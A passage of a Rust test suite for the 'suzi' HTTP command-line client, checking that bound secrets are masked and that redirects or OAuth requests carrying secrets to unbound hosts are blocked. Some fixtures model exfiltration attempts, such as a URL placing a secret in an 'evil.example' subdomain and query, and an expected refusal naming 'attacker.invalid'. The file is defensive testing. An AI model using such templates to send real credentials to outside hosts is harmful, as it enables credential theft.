    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "login.http",
        &format!(
            "# @name browser-login\n# @oauth browser {base}/oauth/browser/token authorize_url={base}/authorize?x=abc{{{{secret:api}}}} client_id=c client_secret={{{{secret:api}}}}\nGET {base}/oauth/browser/protected\n"
        ),
    );
    let proc = OAuthProcess::start(
        dir.path(),
        &[
            "run",
            "login.http",
            "--no-browser",
            "--json",
            "--oauth-login-timeout",
            "1",
        ],
        &[("SUZI_SECRET_API", "secretvalue-71")],
    );
    let authorize_url = proc.read_authorize_url();
    let params = inspect_authorize_url(&authorize_url).params;
    let x = params.get("x").map(String::as_str).unwrap_or("");
    assert!(x.contains("***"), "{authorize_url}");
    assert!(!x.contains("abc"), "{authorize_url}");
    assert!(!authorize_url.contains("secretvalue-71"), "{authorize_url}");
    let (_exit, _out, err) = proc.finish();
    assert!(!err.contains("secretvalue-71"), "{err}");
}

#[test]
fn secret_host_url_userinfo_in_headers_bodies_and_form_fields_blocks_redirect() {
    let dir = TestDir::new("policy-secret-host-url-userinfo-inputs");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write("suzi.toml", "[secrets.hosts]\nhost = [\"127.0.0.1\"]\n");
    let cases = [
        (
            "header.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nX-URL: https://api-key-123@{{{{secret:host}}}}\n",
                source.base(),
                target.addr.port()
            ),
        ),
        (
            "body.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nContent-Type: text/plain\n\nhttps://api-key-123@{{{{secret:host}}}}\n",
                source.base(),
                target.addr.port()
            ),
        ),
        (
            "json-body.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\n{{\"callback\":\"https://api-key-123@{{{{secret:host}}}}\"}}\n",
                source.base(),
                target.addr.port()
            ),
        ),
        (
            "form.http",
            format!(
                "# @form-field callback=https://api-key-123@host\nPOST {}/redirect-to-port-307?port={}\nX-Secret: {{{{secret:host}}}}\n",
                source.base(),
                target.addr.port()
            ),
        ),
    ];
    for (file, content) in cases {
        dir.write(file, &content);
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_HOST", "127.0.0.1")],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert!(!stdout(&out).contains("api-key-123"));
        assert_eq!(target.request_count(), 0);
    }
}

#[test]
fn structured_header_credentials_block_redirect_and_hide_in_dry_run() {
    let dir = TestDir::new("policy-structured-header");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    let header = r#"X-Data: {"password":"literal-password-123","api":"{{secret:api}}"}"#;
    dir.write(
        "header.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\n{header}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "header.http", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-password-123"));
    assert_eq!(target.request_count(), 0);

    let out = suzi_with_env(
        dir.path(),
        &["run", "header.http", "--dry-run", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let request = serde_json::to_string(&doc["results"][0]["request"]).unwrap();
    assert!(!request.contains("literal-password-123"), "{request}");
    assert!(request.contains("***"), "{request}");
    assert!(!stdout(&out).contains("literal-password-123"));
}

#[test]
fn plain_variable_adjacent_short_url_literal_redacted() {
    let dir = TestDir::new("policy-plain-adjacent-short-literal");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\napi = [\"api.example.test\"]\n",
    );
    dir.write(
        "short.http",
        "@id = 42\nGET https://{{id}}abc{{secret:api}}.evil.example/?k={{secret:api}}\n",
    );
    let secret = "secretvalue-71";
    for dry in [true, false] {
        let mut args = vec!["run", "short.http", "--json"];
        if dry {
            args.insert(2, "--dry-run");
        }
        let out = suzi_with_env(dir.path(), &args, &[("SUZI_SECRET_API", secret)]);
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        let url = doc["results"][0]["url"].as_str().unwrap_or("");
        assert!(error.contains("refused GET"), "{error}");
        assert!(url.contains("***"), "{url}");
        for value in [error, url] {
            assert!(!value.to_ascii_lowercase().contains("abc"), "{value}");
        }
        assert!(!stdout(&out).to_ascii_lowercase().contains("abc"));
    }
}

#[test]
fn bound_secret_unmatched_quote_key_blocks_redirect() {
    let dir = TestDir::new("policy-unmatched-quote-key");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    let cases = [
        (
            "body.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nContent-Type: text/plain\n\nit's {{{{secret:api}}}}: literal-key-password-999\n",
                source.base(),
                target.addr.port()
            ),
            "literal-key-password-999",
        ),
        (
            "header.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nX-Note: say \"{{{{secret:api}}}}: literal-header-password-999\n",
                source.base(),
                target.addr.port()
            ),
            "literal-header-password-999",
        ),
    ];
    for (file, content, literal) in cases {
        dir.write(file, &content);
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_API", "password")],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert!(!stdout(&out).contains(literal));
        assert_eq!(target.request_count(), 0);
    }
}

#[test]
fn bound_secret_form_key_without_space_blocks_redirect() {
    let dir = TestDir::new("policy-form-key-no-space");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "form.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: application/x-www-form-urlencoded\n\n{{{{secret:api}}}}=literal-form-password-999\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "form.http", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-form-password-999"));
    assert_eq!(target.request_count(), 0);
}

#[test]
fn redirect_scheme_redacts_short_mixed_case_secret() {
    let dir = TestDir::new("policy-redirect-scheme-redaction");
    let source = TestServer::start();
    let secret = "AbC";
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "scheme.http",
        &format!(
            "GET {}/redirect-custom-scheme\nX-Secret: {{{{secret:api}}}}\n",
            source.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "scheme.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("unsupported URL scheme"), "{error}");
    assert!(!error.to_ascii_lowercase().contains("abc"), "{error}");

    dir.write(
        "oauth-scheme.http",
        &format!(
            "# @oauth client_credentials {}/oauth/token/redirect-custom-scheme client_id=id client_secret={{{{secret:api}}}}\nGET {}/me\n",
            source.base(),
            source.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "oauth-scheme.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("unsupported URL scheme"), "{error}");
    assert!(!error.to_ascii_lowercase().contains("abc"), "{error}");
}

#[test]
fn dry_run_redacts_resolved_basic_auth_values_and_token() {
    let dir = TestDir::new("auth-dry-run-redaction");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\npolicy_api = [\"127.0.0.1\"]\n",
    );
    let user = "basic-dry-user-555";
    let pass = "literal-basic-pass-555";
    let token = STANDARD.encode(format!("{user}:{pass}"));
    let secret = "policy-secret-value-71";
    let url = format!(
        "http://127.0.0.1:9/x/{pass}?user={user}&token={token}&k={{{{secret:policy_api}}}}"
    );
    dir.write(
        "auth.http",
        &format!(
            "@basic_user = {user}\n# @auth basic user={{{{basic_user}}}} password={pass}\nGET {url}\n"
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "auth.http", "--dry-run", "--json"],
        &[("SUZI_SECRET_POLICY_API", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(0),
        "stdout: {} stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let rendered_url = doc["results"][0]["url"].as_str().unwrap();
    assert!(rendered_url.contains("***"), "{rendered_url}");
    let rendered = stdout(&out);
    for needle in [user, pass, token.as_str(), secret] {
        assert!(!rendered.contains(needle), "{rendered}");
    }
}

#[test]
fn bound_secret_non_ascii_and_punctuation_suffix_blocks_redirect() {
    let dir = TestDir::new("policy-mixed-unicode-punct");
    let source = TestServer::start();
    let target = TestServer::start();
    let secret = "bound-mixed-76";
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\noauth_secret = [\"127.0.0.1\"]\n",
    );
    for (file, literal) in [("unicode.http", "пароль"), ("punct.http", "!!!")] {
        let flow = file.trim_end_matches(".http");
        dir.write(
            file,
            &format!(
                "# @oauth client_credentials {}/oauth/token/redirect-to-port?port={} client_id=c client_secret={literal}{{{{secret:oauth_secret}}}}\nGET {}/oauth/protected?flow={flow}\n",
                source.base(),
                target.addr.port(),
                source.base()
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_OAUTH_SECRET", secret)],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        let rendered = stdout(&out) + &stderr(&out);
        assert!(!rendered.contains(secret), "{rendered}");
        assert!(!rendered.contains(literal), "{rendered}");
        assert_eq!(target.request_count(), 0);
    }
}

#[test]
fn bound_secret_multiline_bodies_follow_allowed_redirect() {
    let dir = TestDir::new("policy-multiline-bodies");
    let source = TestServer::start();
    let target = TestServer::start();
    let secret = "password";
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    let yaml_body = "password: {{secret:api}}\nnote: hello";
    let yaml_comment = "password: {{secret:api}}\n# comment";
    let yaml_plain = "password: {{secret:api}}\nplain";
    let form_body = "password={{secret:api}}\nnote=hello";
    for (file, content_type, body) in [
        ("yaml.http", "application/yaml", yaml_body),
        ("yaml-comment.http", "application/yaml", yaml_comment),
        ("yaml-plain.http", "application/yaml", yaml_plain),
        ("form.http", "application/x-www-form-urlencoded", form_body),
    ] {
        dir.write(
            file,
            &format!(
                "# @assert status == 200\nPOST {}/redirect-to-port-307?port={}\nContent-Type: {content_type}\n\n{body}\n",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_API", secret)],
        );
        assert_eq!(
            out.status.code(),
            Some(0),
            "stdout: {} stderr: {}",
            stdout(&out),
            stderr(&out)
        );
    }
    assert_eq!(target.request_count(), 4);
}

#[test]
fn bound_secret_url_path_follows_allowed_redirect_with_query() {
    let dir = TestDir::new("policy-url-path");
    let source = TestServer::start();
    let target = TestServer::start();
    let secret = "path-secret-97";
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "path.http",
        &format!(
            "# @assert status == 200\nPOST {}/redirect-to-port-307/{{{{secret:api}}}}?port={}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "path.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 1);
    assert!(!stdout(&out).contains(secret));
}

#[test]
fn huge_timeout_is_rejected_without_panicking() {
    let dir = TestDir::new("huge-timeout");
    dir.write(
        "huge.http",
        "# @timeout 18446744073709551615\nGET https://example.test/\n",
    );
    let out = suzi(dir.path(), &["run", "huge.http", "--dry-run", "--json"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(stderr(&out).contains("@timeout"), "{}", stderr(&out));
    dir.write("plain.http", "GET https://example.test/\n");
    let out = suzi(
        dir.path(),
        &[
            "run",
            "plain.http",
            "--timeout",
            "18446744073709551615",
            "--dry-run",
        ],
    );
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert!(
        stderr(&out).contains("timeout is too large"),
        "{}",
        stderr(&out)
    );
}

#[test]
fn bound_secret_oauth_token_url_literal_query_blocks_redirect() {
    let dir = TestDir::new("policy-oauth-token-url-literal");
    let source = TestServer::start();
    let target = TestServer::start();
    let secret = "token-url-bound-128";
    let literal = "literal-token-url-password-128";
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "token-url.http",
        &format!(
            "# @oauth client_credentials {}/redirect-to-port-307?token={{{{secret:api}}}}&password={literal}&port={} client_id=id client_secret={{{{secret:api}}}}\nGET {}/oauth/protected?flow=token-url\n",
            source.base(),
            target.addr.port(),
            source.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "token-url.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(
        error.contains(&format!("127.0.0.1:{}", target.addr.port())),
        "{error}"
    );
    assert_eq!(target.request_count(), 0);
    assert_eq!(source.request_count(), 1);
    let rendered = stdout(&out) + &stderr(&out);
    for needle in [secret, literal] {
        assert!(!rendered.contains(needle), "{rendered}");
    }

    let dir = TestDir::new("policy-oauth-token-url-allowed");
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "token-url-allowed.http",
        &format!(
            "# @oauth client_credentials {base_placeholder}/oauth/token/redirect-to-port?token={{{{secret:api}}}}&port={} client_id=id client_secret={{{{secret:api}}}}\n# @assert status == 200\nGET {base_placeholder}/oauth/protected?flow=allowed-token-url\n",
            target.addr.port(),
            base_placeholder = source.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "token-url-allowed.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 1);
    assert_eq!(target.requests()[0].target, "/oauth/token");
}

#[test]
fn bound_secret_oauth_token_redirect_with_client_identity_is_blocked() {
    let dir = TestDir::new("policy-oauth-mtls-redirect");
    let source = TlsServer::start_mtls();
    let target = TlsServer::start_mtls();
    let secret = "mtls-oauth-secret-129";
    dir.write("ca.pem", &source.ca_pem);
    dir.write("client.pem", source.client_cert_pem());
    dir.write("client.key", source.client_key_pem());
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "mtls.http",
        &format!(
            "# @oauth client_credentials https://{}/oauth/token/redirect-mtls?port={} client_id=id client_secret={{{{secret:api}}}}\nGET https://{}/me\n",
            source.addr,
            target.addr.port(),
            source.addr
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &[
            "run",
            "mtls.http",
            "--cacert",
            "ca.pem",
            "--client-cert",
            "client.pem",
            "--client-key",
            "client.key",
            "--json",
        ],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {} stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(
        error.contains(&format!("https://127.0.0.1:{}", target.addr.port())),
        "{error}"
    );
    assert_eq!(target.request_count(), 0);
    assert!(!stdout(&out).contains(secret));
}

#[test]
fn bound_secret_yaml_space_and_single_quoted_keys_block_redirect() {
    let source = TestServer::start();
    let target = TestServer::start();
    for (label, body, literal) in [
        (
            "yaml-space-key",
            "{{secret:api}} x: literal-yaml-space-key-password-999\n",
            "literal-yaml-space-key-password-999",
        ),
        (
            "yaml-single-quote-key",
            "'{{secret:api}}''x': literal-yaml-quote-key-password-999\n",
            "literal-yaml-quote-key-password-999",
        ),
        (
            "yaml-multiline-quote-key",
            "\"{{secret:api}}\n  x\": literal-yaml-multiline-key-password-999\n",
            "literal-yaml-multiline-key-password-999",
        ),
    ] {
        let dir = TestDir::new(label);
        dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
        dir.write(
            "key.http",
            &format!(
                "POST {}/redirect-to-port-307?port={}\nContent-Type: application/yaml\n\n{body}",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", "key.http", "--json"],
            &[("SUZI_SECRET_API", "password")],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert!(!stdout(&out).contains(literal));
        assert_eq!(target.request_count(), 0);
    }
}

#[test]
fn bound_secret_multipart_name_blocks_redirect() {
    let dir = TestDir::new("policy-multipart-name");
    let source = TestServer::start();
    let target = TestServer::start();
    let secret = "password";
    let literal = "literal-multipart-password-124";
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    for (file, disposition) in [
        (
            "multipart-quoted.http",
            "Content-Disposition: form-data; name=\"{{secret:api}}\"",
        ),
        (
            "multipart-spaced.http",
            "Content-Disposition: form-data; name = \"{{secret:api}}\"",
        ),
        (
            "multipart-unquoted.http",
            "Content-Disposition: form-data; name={{secret:api}}",
        ),
        (
            "multipart-single.http",
            "Content-Disposition: form-data; name='{{secret:api}}'",
        ),
        (
            "multipart-spaced-template.http",
            "Content-Disposition: form-data; name={{ secret:api }}",
        ),
        (
            "multipart-semicolon.http",
            "Content-Disposition: form-data; name=\"x;{{secret:api}}\"",
        ),
        (
            "multipart-escaped-quote.http",
            "Content-Disposition: form-data; name=\"x\\\"{{secret:api}}\"",
        ),
    ] {
        dir.write(
            file,
            &format!(
                "POST {}/redirect-to-port-307?port={}\nContent-Type: multipart/form-data; boundary=b\n\n--b\n{disposition}\n\n{literal}\n--b--\n",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_API", secret)],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert_eq!(target.request_count(), 0);
        assert!(!stdout(&out).contains(literal));
    }
}

#[test]
fn bound_secret_url_host_with_port_follows_allowed_redirect() {
    let dir = TestDir::new("policy-url-host-port");
    let source = TestServer::start();
    let target = TestServer::start();
    let host = "127.0.0.1";
    dir.write("suzi.toml", "[secrets.hosts]\nhost = [\"127.0.0.1\"]\n");
    dir.write(
        "host.http",
        &format!(
            "# @assert status == 200\nPOST http://{{{{secret:host}}}}:{}/redirect-to-port-307?port={}\n",
            source.addr.port(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "host.http", "--json"],
        &[("SUZI_SECRET_HOST", host)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 1);

    let literal = "literal-url-password-555";
    dir.write(
        "host-blocked.http",
        &format!(
            "POST http://{{{{secret:host}}}}:{}/redirect-to-port-307?password={literal}&port={}\n",
            source.addr.port(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "host-blocked.http", "--json"],
        &[("SUZI_SECRET_HOST", host)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert_eq!(target.request_count(), 1);
    assert!(!stdout(&out).contains(literal));
}

#[test]
fn bound_secret_oauth_token_url_secret_host_literal_query_blocks_redirect() {
    let dir = TestDir::new("policy-oauth-url-host-literal");
    let source = TestServer::start();
    let target = TestServer::start();
    let host = "127.0.0.1";
    let literal = "literal-oauth-url-password-556";
    dir.write("suzi.toml", "[secrets.hosts]\nhost = [\"127.0.0.1\"]\n");
    dir.write(
        "oauth-url.http",
        &format!(
            "# @oauth client_credentials http://{{{{secret:host}}}}:{}/redirect-to-port-307?password={literal}&port={} client_id=id client_secret={{{{secret:host}}}}\nGET {}/oauth/protected?flow=url-host-literal\n",
            source.addr.port(),
            target.addr.port(),
            source.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "oauth-url.http", "--json"],
        &[("SUZI_SECRET_HOST", host)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert_eq!(target.request_count(), 0);
    assert_eq!(source.request_count(), 1);
    assert!(!stdout(&out).contains(literal));
}

#[test]
fn server_issued_refresh_token_blocks_cross_origin_token_redirect() {
    let dir = TestDir::new("policy-oauth-server-refresh");
    let source = TestServer::start();
    let target = TestServer::start();
    let base = source.base();
    let secret = "bound-refresh-secret-78";
    let initial_refresh = "bound-refresh-init-79";
    let server_refresh = "server-issued-refresh-77c1";
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\noauth_secret = [\"127.0.0.1\"]\nrefresh_secret = [\"127.0.0.1\"]\n",
    );
    dir.write(
        "refresh.http",
        &format!(
            "# @name first\n# @oauth refresh_token {base}/oauth/token/redirect-to-refresh-port?port={} client_id=id client_secret={{{{secret:oauth_secret}}}} refresh_token={{{{secret:refresh_secret}}}}\nGET {base}/oauth/protected\n\n###\n# @name second\n# @oauth refresh_token {base}/oauth/token/redirect-to-refresh-port?port={} client_id=id client_secret={{{{secret:oauth_secret}}}} refresh_token={{{{secret:refresh_secret}}}}\nGET {base}/oauth/protected-401\n",
            target.addr.port(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "refresh.http", "--json"],
        &[
            ("SUZI_SECRET_OAUTH_SECRET", secret),
            ("SUZI_SECRET_REFRESH_SECRET", initial_refresh),
        ],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results[0]["status"], 200, "{doc}");
    let error = results[1]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(
        error.contains(&format!("127.0.0.1:{}", target.addr.port())),
        "{error}"
    );
    let rendered = stdout(&out) + &stderr(&out);
    for needle in [
        secret,
        initial_refresh,
        server_refresh,
        "server-access-token-77",
    ] {
        assert!(!rendered.contains(needle), "{rendered}");
    }
    assert_eq!(target.request_count(), 1);
}

#[test]
fn bound_secret_oauth_token_redirect_follows_allowed_host_and_refuses_disallowed() {
    let dir = TestDir::new("policy-oauth-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    let base = source.base();
    let secret = "bound-oauth-redirect-75";
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\noauth_secret = [\"127.0.0.1\"]\n",
    );
    dir.write(
        "allowed.http",
        &format!(
            "# @oauth client_credentials {base}/oauth/token/redirect-to-port?port={} client_id=id client_secret={{{{secret:oauth_secret}}}}\n# @assert status == 200\nGET {base}/oauth/protected?flow=allowed\n",
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "allowed.http", "--json"],
        &[("SUZI_SECRET_OAUTH_SECRET", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 1);
    assert_eq!(target.requests()[0].target, "/oauth/token");

    let before = source.request_count();
    dir.write(
        "refused.http",
        &format!(
            "# @oauth client_credentials {base}/oauth/token/redirect-external client_id=id client_secret={{{{secret:oauth_secret}}}}\nGET {base}/oauth/protected?flow=refused\n"
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "refused.http", "--json"],
        &[("SUZI_SECRET_OAUTH_SECRET", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("refused POST"), "{error}");
    assert!(error.contains("not bound"), "{error}");
    assert!(error.contains("attacker.invalid:9999"), "{error}");
    assert!(!stdout(&out).contains(secret));
    assert_eq!(source.request_count(), before + 1);
    let requests = source.requests();
    assert!(
        !requests[before..]
            .iter()
            .any(|request| request.target.contains("flow=refused")),
        "{requests:?}"
    );
}

#[test]
fn bound_secret_graphql_or_key_context_blocks_mixed_redirect() {
    let source = TestServer::start();
    let target = TestServer::start();

    let dir = TestDir::new("policy-graphql-mixed");
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "graphql.http",
        &format!(
            "# @graphql\n# @graphql-variables {{\"id\": {{{{secret:api}}}}, \"password\": \"literal-graphql-password-92\"}}\nPOST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\nquery {{ me }}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "graphql.http", "--json"],
        &[("SUZI_SECRET_API", "12345")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-graphql-password-92"));
    assert_eq!(target.request_count(), 0);

    let dir = TestDir::new("policy-key-mixed");
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "key.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\n{{\"{{{{secret:api}}}}\":\"literal-key-password-93\"}}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "key.http", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-key-password-93"));
    assert_eq!(target.request_count(), 0);
}

#[test]
fn bound_secret_url_query_follows_allowed_hop_and_blocks_literal_query() {
    let dir = TestDir::new("policy-url-query");
    let source = TestServer::start();
    let target = TestServer::start();
    let secret = "url-query-secret-94";
    let literal = "literal-query-secret-95";
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "allowed.http",
        &format!(
            "# @assert status == 200\nPOST {}/redirect-to-port-307?token={{{{secret:api}}}}&port={}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "allowed.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 1);
    assert!(!stdout(&out).contains(secret));

    for (file, separator) in [("allowed-semicolon.http", ';'), ("allowed-comma.http", ',')] {
        dir.write(
            file,
            &format!(
                "# @assert status == 200\nPOST {}/redirect-to-port-307?token={{{{secret:api}}}}{separator}x=1&port={}\n",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_API", secret)],
        );
        assert_eq!(
            out.status.code(),
            Some(0),
            "stdout: {} stderr: {}",
            stdout(&out),
            stderr(&out)
        );
    }
    assert_eq!(target.request_count(), 3);

    let before = target.request_count();
    dir.write(
        "blocked.http",
        &format!(
            "POST {}/redirect-to-port-307?token={{{{secret:api}}}}&password={literal}&port={}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "blocked.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains(literal), "{}", stdout(&out));
    assert!(!stdout(&out).contains(secret), "{}", stdout(&out));
    assert_eq!(target.request_count(), before);
}

fn suzi_bin() -> Command {
    let mut cmd = Command::new(env!("CARGO_BIN_EXE_suzi"));
    let home = std::env::temp_dir().join(format!("suzi-test-empty-home-{}", std::process::id()));
